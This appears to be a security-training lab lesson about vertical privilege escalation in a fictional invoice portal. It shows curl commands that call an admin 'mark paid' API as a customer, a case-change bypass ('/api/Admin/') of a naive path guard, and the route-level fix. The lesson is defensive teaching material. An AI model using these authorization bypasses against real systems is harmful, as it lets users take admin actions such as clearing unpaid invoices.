---
id: vertical-admin-api
category: A01
vulnerability: Privilege escalation
title: A customer calling the back office's admin API
target: portal
entry: login
modes: vulnerable, naive, fixed
order: 40
cwe: CWE-863
severity: 4
severity_reason: A customer runs the back office's admin action: marking invoices paid
guide-1-field: customer
guide-2-field: secret
guide-2-submit: default
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html
source: portal/src/variants/vertical-admin-api
---

## What

The Nordvik back office has a new page, **Open invoices**. Staff mark an invoice paid when the money
arrives: the **Mark paid** button calls `POST api/admin/invoices/<number>/paid`. The page itself
checks that you are an admin, and customers never see the button.

The API behind the button only checks that **someone** is signed in. And the portal has one client
bundle, `portal.js`, served to every visitor, that names every API the pages call, the admin ones
included. A customer who reads it can call the admin API herself and mark her own invoices paid
without paying them.

This is **vertical privilege escalation**: a user performs an action of a higher role. Hiding a
button, a link or a page is not access control; the server has to check the role on every request
that needs it.

## Demo

**1. Vulnerable.** Sign in to the portal in the Victim pane as Anna. The customer name:

```victim
anna.berg
```

and the password:

```victim
midsommar-pole-7
```

Her invoice `NV-2021-0192` is **open**: 636 SEK for four coffee mugs. From the attacker box, sign in
as Anna and keep the session cookie,

```attacker-terminal
curl -s -c ~/portal.jar -o /dev/null -w '%{http_code} -> %{redirect_url}\n' -X POST http://portal:3000/v/vertical-admin-api/vulnerable/login -d customer=anna.berg -d secret=midsommar-pole-7
```

then read the portal's client bundle and look for API paths:

```attacker-terminal
curl -s -b ~/portal.jar http://portal:3000/v/vertical-admin-api/vulnerable/portal.js | grep -o 'api/admin/[^`]*'
```

`api/admin/invoices/${n}/paid`: the back office's Mark paid, with the invoice number in the path.
The API takes only what the portal's own script sends, the portal's `Origin` and a JSON body, so that
no other site's form can use a signed-in admin's session. That stops cross-site requests, not Anna:
curl sends both headers (`--json '{}'` is a JSON POST). Call it for Anna's own invoice:

```attacker-terminal
curl -s -b ~/portal.jar -w '\n' -H 'Origin: http://127.0.0.1:8082' --json '{}' http://portal:3000/v/vertical-admin-api/vulnerable/api/admin/invoices/NV-2021-0192/paid
```

`{"number":"NV-2021-0192","status":"paid"}`. Look at her invoices:

```attacker-terminal
curl -s -b ~/portal.jar http://portal:3000/v/vertical-admin-api/vulnerable/invoices | grep -oP 'NV-2021-0192.*?badge-[a-z]+'
```

`badge-paid`. Reload **My invoices** in the Victim pane:

```victim-link
invoices
```

`NV-2021-0192` is **paid**. Nobody paid it. The trace strip shows the API's only check, "signed in
as anna.berg (customer) → allowed", and the `UPDATE`.

**2. Naive fix.** Reset the customer portal first (the vulnerable demo already paid the invoice),
then switch to *Naive fix* (press `2`). Someone has added a guard in front of every route: a request
whose path starts with `/api/admin/` must come from an admin. Sign in as Anna again,

```attacker-terminal
curl -s -c ~/portal-naive.jar -o /dev/null -X POST http://portal:3000/v/vertical-admin-api/naive/login -d customer=anna.berg -d secret=midsommar-pole-7
```

and send the same request:

```attacker-terminal
curl -s -b ~/portal-naive.jar -w '\n' -H 'Origin: http://127.0.0.1:8082' --json '{}' http://portal:3000/v/vertical-admin-api/naive/api/admin/invoices/NV-2021-0192/paid
```

`{"error":"Admins only."}`, and the trace shows "role check: … anna.berg is a customer → refused".
Now write one letter in upper case:

```attacker-terminal
curl -s -b ~/portal-naive.jar -w '\n' -H 'Origin: http://127.0.0.1:8082' --json '{}' http://portal:3000/v/vertical-admin-api/naive/api/Admin/invoices/NV-2021-0192/paid
```

`{"number":"NV-2021-0192","status":"paid"}`. `/api/Admin/` doesn't start with `/api/admin/`, so the
guard lets it through, but Express matches routes without regard to case, so it still reaches the
admin route. The trace shows only the signed-in check for `POST /api/Admin/…`. Sign in as Anna in
the Victim pane and her invoice is paid again.

**3. Fixed.** Reset the customer portal first (the bypass paid the invoice), then switch to *Fixed*
(press `3`). Sign in as Anna with a fresh jar,

```attacker-terminal
curl -s -c ~/portal-fixed.jar -o /dev/null -X POST http://portal:3000/v/vertical-admin-api/fixed/login -d customer=anna.berg -d secret=midsommar-pole-7
```

and send both requests:

```attacker-terminal
curl -s -b ~/portal-fixed.jar -w '\n' -H 'Origin: http://127.0.0.1:8082' --json '{}' http://portal:3000/v/vertical-admin-api/fixed/api/admin/invoices/NV-2021-0192/paid
```

```attacker-terminal
curl -s -b ~/portal-fixed.jar -w '\n' -H 'Origin: http://127.0.0.1:8082' --json '{}' http://portal:3000/v/vertical-admin-api/fixed/api/Admin/invoices/NV-2021-0192/paid
```

Both answer `{"error":"Admins only."}`, and so would `API/ADMIN`: the role check is on the route
itself, so every path that reaches the route meets it. Anna's invoice stays **open**. As admin
(`admin`, `nordvik-admin-demo-only`) the back office's **Open invoices** page still marks invoices
paid in every mode.

Reset the customer portal to put the data back.

## Why

The vulnerable API route has one guard, the sign-in check:

```ts
api: [requireSignedIn],
```

`requireSignedIn` proves that the request has a session. It says nothing about the session's role.
The role check lived in the page that draws the button, and the button is not the only way to send
the request: `portal.js`, served to everyone, names the path.

The naive fix adds a global guard that checks the role for admin paths:

```ts
before: (req, res, next) => (req.path.startsWith("/api/admin/") ? requireAdmin(req, res, next) : next()),
```

`startsWith` compares strings exactly, case and all. Express's router doesn't: by default routes are
case-insensitive, so `/api/Admin/invoices/NV-2021-0192/paid` matches the route
`/api/admin/invoices/:number/paid`, while `req.path` keeps the case the client sent. The guard and
the router disagree about what an admin path is, and the attacker picks the spelling that only the
router accepts. Case is one mismatch between a string check and the router; any other rule the
router applies and the check doesn't is another way past it.

## Fix

The fixed route checks the role itself, after the session, from the server-side session's user:

```ts
api: [requireSignedIn, requireAdmin],
```

`requireAdmin` refuses anything but a session whose role is `admin`, no session included: **deny by
default**. Because it runs on the route, it can't miss a spelling of the path. Every request the
router hands to the admin handler has been through it.

Better still, put the admin API on a router of its own and guard the whole router: `const admin =
express.Router(); admin.use(requireAdmin);` mounted at `/api/admin`. Then a new admin route is
protected the day it is written, not when someone remembers to add the check. Hiding the button
from customers is good design, but it is not a check: the server decides on every request.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- Check the role on the server, for every request that needs it, at the route (or on a router that
  holds only admin routes), not in the page that draws the button.
- Deny by default: no session, an unknown role and a customer are all refused.
- Don't guess the router's matching with string checks on the path: the router
  ignores case, `startsWith` doesn't. Attach the check to the route itself.
- Client bundles are public. Every API they name will be called by someone it wasn't meant for.
- Weakness: [CWE-863: Incorrect Authorization](https://cwe.mitre.org/data/definitions/863.html).
- Further reading: the [OWASP Authorization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html).
